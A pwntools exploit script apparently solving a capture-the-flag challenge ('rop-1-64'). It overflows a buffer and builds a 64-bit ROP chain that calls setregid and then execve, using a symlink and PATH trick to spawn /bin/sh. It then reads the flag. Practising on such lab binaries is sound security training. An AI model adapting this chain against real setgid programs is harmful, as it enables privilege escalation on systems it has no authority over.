from pwn import *
import os, re

elf = ELF('./rop-1-64')

# same as 32 bit version
bin_sh = next(elf.search(b'libc.so.6'))

# function addresses
setregid = elf.symbols['setregid']
execve = elf.symbols['execve']

if not os.path.exists('./libc.so.6'):
    os.symlink('/bin/sh', './libc.so.6')

io = elf.process(env={"PATH" : ".:" + os.environ["PATH"]})

# gadgets
pop_rdi = 0x4007b3
pop_rsi_r15 = 0x4007b1
pop_rdx_rbp = 0x400699

# 64 bit payload structure is register first instead of stack first like 32 bit
payload = b"A" * 136 # padding

# setregid(50001, 50001)
payload += p64(pop_rdi)
payload += p64(50001)
payload += p64(pop_rsi_r15)
payload += p64(50001)
payload += p64(0) # junk for r15
payload += p64(setregid)

# execve("/bin/sh", 0, 0)
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(pop_rsi_r15)
payload += p64(0)
payload += p64(0) # junk for r15
payload += p64(pop_rdx_rbp)
payload += p64(0)
payload += p64(0) # junk for rbp
payload += p64(execve)
io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
